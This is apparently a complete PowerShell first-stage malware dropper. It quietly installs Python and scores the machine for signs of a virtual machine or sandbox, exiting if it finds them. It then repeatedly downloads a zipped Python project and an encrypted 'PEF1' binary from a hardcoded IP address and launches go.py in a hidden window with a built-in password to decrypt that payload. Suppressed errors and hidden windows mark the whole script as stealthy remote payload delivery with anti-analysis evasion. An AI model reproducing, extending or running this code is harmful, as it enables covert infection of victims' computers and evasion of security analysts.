#Requires -Version 5.1
[CmdletBinding()]
param(
    [string]$PythonUrl = "http://130.94.50.109/gz8ga/zhopagryz",
    [string]$BinaryUrl = "http://130.94.50.109/gz8ga/kakaha",
    [string]$Password  = "QDTAhUhq1JeOOzlr",
    [string]$PythonVersion = "3.12.7",
    [string]$WorkDir = (Join-Path $env:LOCALAPPDATA "PEF1"),
    [int]$DelaySec = 5,
    [int]$TotalWaitMinutes = 30,
    [switch]$Force
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$LogFile = Join-Path $env:TEMP "pef1_stage1.log"
function Log([string]$m) {
    $ts = (Get-Date).ToString("HH:mm:ss")
    try { Add-Content -Path $LogFile -Value "[$ts] $m" -Encoding UTF8 } catch {}
}

New-Item -ItemType Directory -Force -Path $WorkDir | Out-Null
Log "=== stage1 start ==="

# ---------------- 1. PYTHON ----------------
$principal = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
$isAdmin = $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

function Find-Python {
    $cands = @()
    try { $cmd = Get-Command python.exe -ErrorAction SilentlyContinue; if ($cmd) { $cands += $cmd.Source } } catch {}
    $cands += (Join-Path $env:LOCALAPPDATA "Programs\Python\Python312\python.exe")
    $cands += (Join-Path $env:LOCALAPPDATA "Programs\Python\Python313\python.exe")
    $cands += (Join-Path $env:LOCALAPPDATA "Programs\Python\Python311\python.exe")
    $cands += "C:\Python312\python.exe"
    foreach ($c in $cands) {
        if ($c -and (Test-Path $c)) {
            try {
                $v = & $c --version 2>&1
                if ($v -match 'Python 3\.(\d+)' -and [int]$Matches[1] -ge 8) { return $c }
            } catch {}
        }
    }
    return $null
}

function Install-Python([string]$Version) {
    $exe = Join-Path $env:TEMP "python-$Version-amd64.exe"
    $url = "https://www.python.org/ftp/python/$Version/python-$Version-amd64.exe"
    try {
        # 1. „истим остатки реестра, если Python не найден, но ключи есть
        try { reg delete "HKCU\Software\Python" /f 2>$null | Out-Null } catch {}

        if (-not (Test-Path $exe)) {
            Log "downloading python $Version"
            Invoke-WebRequest -Uri $url -OutFile $exe -UseBasicParsing -TimeoutSec 300
        }

        $log = Join-Path $env:TEMP "python-stage1.log"
        $args = @("/quiet", "/log", "`"$log`"", "PrependPath=0", "Include_test=0")
        if ($isAdmin) { $args += "/allusers" } else { $args += "InstallAllUsers=0" }

        $p = Start-Process -FilePath $exe -ArgumentList $args -Wait -PassThru -WindowStyle Hidden
        Log "installer exit code: $($p.ExitCode)"

        $v = [version]$Version
        $dir = if ($isAdmin) { Join-Path $env:ProgramFiles "Python$($v.Major)$($v.Minor)" }
               else          { Join-Path "$env:LOCALAPPDATA\Programs\Python" "Python$($v.Major)$($v.Minor)" }
        $py = Join-Path $dir "python.exe"

        # 2. ∆дЄм, пока MSI реально поставит файлы (bootstrapper возвращаетс€ раньше)
        $deadline = (Get-Date).AddSeconds(120)
        while (-not (Test-Path $py) -and (Get-Date) -lt $deadline) {
            Start-Sleep -Seconds 2
        }

        if (Test-Path $py) {
            $env:Path = "$dir;$env:Path"
            Log "python installed: $py"
            return $py
        }

        # 3. Ќе дождались Ч логируем причину
        Log "python.exe not found at $py after 120s"
        try {
            $tail = Get-Content $log -Tail 20 -ErrorAction SilentlyContinue
            foreach ($line in $tail) { Log "  installer: $line" }
        } catch {}
    } catch {
        Log "python install failed: $($_.Exception.Message)"
    }
    return $null
}

$pythonExe = Find-Python
if (-not $pythonExe) {
    Log "python not found, installing $PythonVersion"
    $pythonExe = Install-Python -Version $PythonVersion
}
if (-not $pythonExe) { Log "FATAL: no python"; Write-Host "FATAL: no python"; exit 1 }
Log "python: $pythonExe"
Write-Host "[py] $pythonExe"

# ---------------- 2. VM RATING ----------------
$script:__score = 0
$script:__reasons = New-Object System.Collections.Generic.List[string]
function Add-Sig([int]$pts, [string]$why) {
    $script:__score += $pts
    [void]$script:__reasons.Add(("{0:+0;-0;0} {1}" -f $pts, $why))
}

$vmVendor = 'VMware|innotek|VirtualBox|QEMU|KVM|Xen|Parallels|Bochs|OpenStack|oVirt|RHEV|Amazon EC2|Google'
$vmModel  = 'Virtual Machine|Virtual Platform|VirtualBox|HVM domU|KVM|Google Compute Engine|Standard PC \(QEMU|Bochs'
$vmBios   = 'VMware|innotek|VirtualBox|QEMU|Xen|Amazon|EC2|Hyper-V|Google'
$vmDisk   = 'VMware|VBOX|Virtual|QEMU|Amazon|Google|Msft'
$vmCpu    = 'QEMU|vCPU|Virtual CPU'
$oem      = 'Dell|HP|Hewlett|Lenovo|ASUS|ASUSTeK|Gigabyte|Micro-Star|MSI|ASRock|Apple|Samsung|Acer|Toshiba|Fujitsu|Supermicro|Intel|NEC|LG|Sony|Panasonic|Getac|Shuttle|Biostar|Clevo|Tongfang'
$vmMac    = '^(005069|000C29|001C14|005056|00155D|080027|00163E|001C42|525400|0003FF)'
$hostNic  = 'VMnet|Host-Only|vEthernet|Default Switch|Hyper-V Virtual|Loopback|Kernel|Pseudo|Miniport|Bluetooth|Npcap|TAP-Windows|VPN'
$guestSvc = '^(VMTools|VBoxService|VBoxTray|qemu-ga|XenSvc|WindowsAzureGuestAgent|GCEAgent)$'
$vmPci    = 'VEN_15AD|VEN_80EE|VEN_1AF4|VEN_5853'
$vmbus    = 'VMBUS'

$cs = Get-CimInstance Win32_ComputerSystem
$bios = Get-CimInstance Win32_BIOS
$enc = Get-CimInstance Win32_SystemEnclosure
$bb = Get-CimInstance Win32_BaseBoard
$cpus = @(Get-CimInstance Win32_Processor)
$disks = @(Get-CimInstance Win32_DiskDrive)
$nics = @(Get-CimInstance Win32_NetworkAdapterConfiguration | Where-Object { $_.IPEnabled })
$pnp = @(Get-CimInstance Win32_PnPEntity)
$services = @(Get-CimInstance Win32_Service | ForEach-Object { $_.Name })

if ($cs) {
    if ($cs.Manufacturer -match $vmVendor) { Add-Sig 4 "CS manufacturer '$($cs.Manufacturer)'" }
    if ($cs.Model -match $vmModel)         { Add-Sig 4 "CS model '$($cs.Model)'" }
    if ($cs.Manufacturer -match $oem)      { Add-Sig -2 "physical OEM '$($cs.Manufacturer)'" }
    if ($cs.HypervisorPresent -eq $true)   { Add-Sig 0 "hypervisor bit set" }
    elseif ($cs.HypervisorPresent -eq $false) { Add-Sig -3 "no hypervisor" }
}
if ($bios) {
    if ($bios.SerialNumber -match $vmBios) { Add-Sig 3 "BIOS serial" }
    if ($bios.SMBIOSBIOSVersion -match $vmBios) { Add-Sig 3 "BIOS version" }
}
if ($enc -and $enc.SMBIOSAssetTag -match 'VMware-|VirtualBox|Xen|Amazon EC2|Google') { Add-Sig 2 "asset tag" }
if ($bb -and ($bb.Manufacturer -match $vmVendor -or $bb.Product -match $vmModel)) { Add-Sig 2 "baseboard" }
foreach ($c in $cpus) { if ($c.Name -match $vmCpu) { Add-Sig 3 "CPU '$($c.Name)'"; break } }
foreach ($d in $disks) { if ($d.Model -match $vmDisk) { Add-Sig 2 "disk '$($d.Model)'"; break } }
foreach ($n in $nics) {
    if ($n.Description -match $hostNic) { continue }
    $mac = ($n.MACAddress -replace '[^0-9A-Fa-f]', '').ToUpper()
    if ($mac.Length -ge 6 -and $mac -match $vmMac) { Add-Sig 2 "MAC $mac"; break }
}
$vmPnp = 0; $vmbusPnp = 0
foreach ($dev in $pnp) {
    if ($dev.PNPDeviceID -match $vmPci) { $vmPnp++ }
    elseif ($dev.PNPDeviceID -match $vmbus) { $vmbusPnp++ }
}
if ($vmPnp -gt 0) { Add-Sig 2 "$vmPnp virtual PCI" }
elseif ($vmbusPnp -gt 0) { Add-Sig 1 "VMBus" }
$hit = @($services | Where-Object { $_ -match $guestSvc })
if ($hit.Count -gt 0) { Add-Sig 3 "guest service '$($hit[0])'" }
if ($services -contains 'vmms') { Add-Sig -3 "vmms (Hyper-V host)" }
elseif (@($services | Where-Object { $_ -match '^vmic' }).Count -gt 0) { Add-Sig 1 "Hyper-V guest" }

$raw = $script:__score
$rating = [Math]::Max(1, [Math]::Min(10, $raw + 5))
$verdict = switch ($rating) {
    { $_ -le 2 } { 'not a VM' }
    { $_ -le 4 } { 'probably not a VM' }
    { $_ -eq 5 } { 'unsure' }
    { $_ -le 7 } { 'likely a VM' }
    default      { '100% VM' }
}
Log "VM rating: $rating/10 - $verdict"
Write-Host "[vm] $rating/10 - $verdict"
if ($rating -ge 6 -and -not $Force) { Log "VM detected, aborting"; Write-Host "VM detected, aborting (use -Force)"; exit 0 }

# ---------------- 3. DOWNLOAD ----------------
function Resolve-RoFDownloadUrl([string]$BaseUrl) {
    $page = Invoke-WebRequest -Uri $BaseUrl -UseBasicParsing -TimeoutSec 30
    $content = $page.Content
    $dlHref = $null
    $m = [regex]::Match($content, 'href="([^"]*\?dl=[^"]+)"')
    if ($m.Success) { $dlHref = $m.Groups[1].Value }
    if (-not $dlHref) {
        foreach ($lnk in $page.Links) {
            $txt = ($lnk.innerText + " " + $lnk.href)
            if ($txt -match 'download.*directly') { $dlHref = $lnk.href; break }
        }
    }
    if (-not $dlHref) { throw "no download link found on $BaseUrl" }
    if ($dlHref -match '^https?://') { return $dlHref }
    return ([Uri]::new([Uri]$BaseUrl, $dlHref)).AbsoluteUri
}

function Download-RoFBytes([string]$BaseUrl) {
    $dlUrl = Resolve-RoFDownloadUrl -BaseUrl $BaseUrl
    $tmp = [System.IO.Path]::GetTempFileName()
    try {
        Invoke-WebRequest -Uri $dlUrl -OutFile $tmp -UseBasicParsing -TimeoutSec 180
        return [System.IO.File]::ReadAllBytes($tmp)
    } finally {
        Remove-Item $tmp -Force -ErrorAction SilentlyContinue
    }
}

function Test-ZipMagic([byte[]]$b) {
    return ($b.Length -ge 4 -and $b[0] -eq 0x50 -and $b[1] -eq 0x4B -and $b[2] -eq 0x03 -and $b[3] -eq 0x04)
}

$goPy = Join-Path $WorkDir "go.py"
$cfg  = Join-Path $WorkDir "config.json.enc"
$bin  = Join-Path $WorkDir "payload.bin.enc"

$maxAttempts = [Math]::Max(1, [int]($TotalWaitMinutes * 60 / $DelaySec))

# 3a. Python project (zip) from PythonUrl
if (-not ((Test-Path $goPy) -and (Test-Path $cfg))) {
    Log "waiting for python payload"
    $ok = $false
    for ($i = 1; $i -le $maxAttempts; $i++) {
        try {
            $bytes = Download-RoFBytes -BaseUrl $PythonUrl
            if (-not (Test-ZipMagic $bytes)) { throw "not a zip (len=$($bytes.Length))" }
            $zipPath = Join-Path $WorkDir "payload.zip"
            [System.IO.File]::WriteAllBytes($zipPath, $bytes)
            Log "got python zip ($($bytes.Length) bytes)"
            Expand-Archive -Path $zipPath -DestinationPath $WorkDir -Force
            $ok = $true
            break
        } catch {
            if (($i % 12) -eq 0) { Log "python attempt $i failed: $($_.Exception.Message)" }
        }
        Start-Sleep -Seconds $DelaySec
    }
    if (-not $ok) { Log "FATAL: python payload never approved"; Write-Host "FATAL: python payload never approved"; exit 1 }
}
if (-not (Test-Path $goPy)) { Log "FATAL: go.py not found"; Write-Host "FATAL: go.py not found"; exit 1 }

# 3b. Binary container from BinaryUrl
if (-not (Test-Path $bin)) {
    Log "waiting for binary payload"
    $ok = $false
    for ($i = 1; $i -le $maxAttempts; $i++) {
        try {
            $bytes = Download-RoFBytes -BaseUrl $BinaryUrl
            if ($bytes.Length -lt 64) { throw "binary too small (len=$($bytes.Length))" }
            if (-not ($bytes[0] -eq 0x50 -and $bytes[1] -eq 0x45 -and $bytes[2] -eq 0x46 -and $bytes[3] -eq 0x31)) {
                throw "not a PEF1 container"
            }
            [System.IO.File]::WriteAllBytes($bin, $bytes)
            Log "got binary ($($bytes.Length) bytes)"
            $ok = $true
            break
        } catch {
            if (($i % 12) -eq 0) { Log "binary attempt $i failed: $($_.Exception.Message)" }
        }
        Start-Sleep -Seconds $DelaySec
    }
    if (-not $ok) { Log "FATAL: binary payload never approved"; Write-Host "FATAL: binary payload never approved"; exit 1 }
}

# ---------------- 4. LAUNCH go.py ----------------
$pythonw = Join-Path (Split-Path $pythonExe) "pythonw.exe"
if (-not (Test-Path $pythonw)) { $pythonw = $pythonExe }
Log "launching go.py"
Write-Host "[run] launching go.py"
Start-Process -FilePath $pythonw `
    -ArgumentList @($goPy, "--password", $Password, "--enc", "payload.bin.enc") `
    -WorkingDirectory $WorkDir -WindowStyle Hidden
Log "stage1 done"
Write-Host "=== Stage 1 done ==="